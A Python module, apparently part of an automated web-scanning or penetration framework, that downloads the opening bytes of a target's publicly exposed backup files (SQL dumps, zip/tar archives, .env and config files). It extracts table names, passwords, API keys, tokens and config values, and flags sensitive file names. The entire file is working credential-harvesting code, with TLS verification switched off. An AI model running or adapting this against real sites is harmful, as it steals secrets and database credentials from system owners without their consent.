"""
backup_grabber — 备份文件泄露时尝试下载并提取信息
触发条件: source_leak 发现 .tar.gz / .zip / .sql / .bak 等备份文件
动作: 下载文件头部，提取文件列表或数据库结构
"""
import sys
import os
import json
import re
import struct
import httpx

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


def main():
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument("--target", required=True)
    parser.add_argument("--db", required=True)
    parser.add_argument("--asset", required=True)
    args = parser.parse_args()

    client = httpx.Client(timeout=30, verify=False, follow_redirects=True)

    # HEAD 请求获取大小
    try:
        head = client.head(args.asset)
    except Exception:
        print(json.dumps({"status": "fail", "reason": "timeout"}))
        return

    content_length = int(head.headers.get("Content-Length", "0"))
    if content_length > 200 * 1024 * 1024:  # > 200MB 跳过
        print(json.dumps({"status": "skip", "reason": f"too large: {content_length // 1024 // 1024}MB"}))
        return

    # 下载头部（前 64KB 即可分析）
    try:
        resp = client.get(args.asset, headers={"Range": "bytes=0-65535"})
    except Exception:
        print(json.dumps({"status": "fail", "reason": "download failed"}))
        return

    if not resp or resp.status_code not in (200, 206):
        print(json.dumps({"status": "fail", "reason": f"HTTP {resp.status_code if resp else 'timeout'}"}))
        return

    data = resp.content
    url_lower = args.asset.lower()
    findings = {}

    # SQL dump 分析
    if url_lower.endswith(".sql") or url_lower.endswith(".sql.gz"):
        text = data[:50000].decode("utf-8", errors="replace")
        tables = re.findall(r'CREATE\s+TABLE\s+(?:IF\s+NOT\s+EXISTS\s+)?`?(\w+)`?', text, re.IGNORECASE)
        if tables:
            findings["sql_tables"] = tables[:30]
        inserts = re.findall(r'INSERT\s+INTO\s+`?(\w+)`?\s+VALUES', text, re.IGNORECASE)
        if inserts:
            findings["inserts"] = inserts[:10]
        creds = re.findall(
            r"(?:password|passwd|secret|api[_-]?key)[\'\"\s:=]+([^\s'\";]{6,64})",
            text, re.IGNORECASE
        )
        if creds:
            findings["credentials"] = creds[:10]

    # 源码压缩包分析
    elif url_lower.endswith((".tar.gz", ".tgz", ".tar", ".zip")):
        if url_lower.endswith(".zip"):
            findings["format"] = "zip"
            # 简单 ZIP 解析
            try:
                pos = 0
                files = []
                while pos < len(data) - 30:
                    if data[pos:pos+4] == b"PK\x03\x04":
                        name_len = struct.unpack_from("<H", data, pos + 26)[0]
                        extra_len = struct.unpack_from("<H", data, pos + 28)[0]
                        name = data[pos+30:pos+30+name_len].decode("utf-8", errors="replace")
                        files.append(name)
                        pos += 30 + name_len + extra_len
                    else:
                        pos += 1
                    if len(files) >= 200:
                        break
                if files:
                    findings["files"] = files[:100]
                    # 敏感文件
                    sensitive_patterns = [".env", "config", "password", "secret", "key", "database",
                                          "wp-config", "settings.py", "application.properties"]
                    findings["sensitive_files"] = [f for f in files if any(p in f.lower() for p in sensitive_patterns)][:20]
            except Exception:
                pass
        else:
            findings["format"] = "tar.gz/tar"
            try:
                # Gzip magic
                if data[:2] == b"\x1f\x8b":
                    findings["compressed"] = "gzip"
            except Exception:
                pass

    # .env / 配置文件
    elif ".env" in url_lower or url_lower.endswith((".cfg", ".conf", ".ini", ".yaml", ".yml")):
        text = data[:50000].decode("utf-8", errors="replace")
        keys = re.findall(
            r'(\w*(?:KEY|SECRET|PASSWORD|PASSWD|TOKEN|HOST|PORT|DSN|URI|URL)\w*)\s*[:=]\s*["\']?([^\s"\'<>&]{4,128})["\']?',
            text, re.IGNORECASE
        )
        if keys:
            findings["config_keys"] = {k: v[:40] + ("..." if len(v) > 40 else "") for k, v in keys[:30]}

    output = {
        "status": "ok" if findings else "partial",
        "action": "backup_grabber",
        "size": content_length,
        "findings": findings,
        "summary": _summary(findings)
    }
    print(json.dumps(output, ensure_ascii=False))


def _summary(f: dict) -> str:
    parts = []
    if "sql_tables" in f:
        parts.append(f"SQL表:{len(f['sql_tables'])}")
    if "credentials" in f:
        parts.append(f"凭据:{len(f['credentials'])}")
    if "files" in f:
        parts.append(f"文件:{len(f['files'])}")
    if "sensitive_files" in f:
        parts.append(f"敏感文件:{len(f['sensitive_files'])}")
    if "config_keys" in f:
        parts.append(f"配置项:{len(f['config_keys'])}")
    return " | ".join(parts) if parts else "备份文件已确认存在，无法自动解析"


if __name__ == "__main__":
    main()
